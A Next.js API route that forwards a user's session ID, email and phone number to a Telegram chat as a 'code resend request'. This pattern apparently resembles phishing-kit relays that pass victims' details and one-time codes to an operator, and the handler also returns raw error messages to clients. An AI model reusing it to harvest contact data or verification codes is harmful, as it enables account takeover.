import { NextRequest, NextResponse } from 'next/server';
import { sendMessage } from '@/lib/telegram';

export async function POST(request: NextRequest) {
  try {
    const { sessionId, email, phone } = await request.json();

    if (!sessionId || !email || !phone) {
      return NextResponse.json(
        { success: false, error: 'Missing required fields' },
        { status: 400 }
      );
    }

    const chatId = process.env.TELEGRAM_CHAT_ID;
    if (!chatId) {
      console.warn('TELEGRAM_CHAT_ID not set');
      return NextResponse.json(
        { success: false, error: 'Telegram not configured' },
        { status: 500 }
      );
    }

    const message = `
🔄 CODE RESEND REQUEST

Session ID: ${sessionId}
Email: ${email}
Phone: ${phone}

User is requesting to resend verification code.
`.trim();

    console.log(`Sending resend code request to Telegram for session: ${sessionId}`);
    const sent = await sendMessage(chatId, message, {
      parse_mode: 'HTML',
    });

    if (!sent) {
      console.error('Failed to send resend code notification to Telegram');
      return NextResponse.json(
        { success: false, error: 'Failed to send to Telegram' },
        { status: 500 }
      );
    }

    console.log('Resend code notification sent successfully');
    return NextResponse.json({ success: true });
  } catch (error) {
    console.error('Error notifying resend code:', error);
    return NextResponse.json(
      {
        success: false,
        error: 'Internal server error',
        debug: error instanceof Error ? error.message : String(error)
      },
      { status: 500 }
    );
  }
}
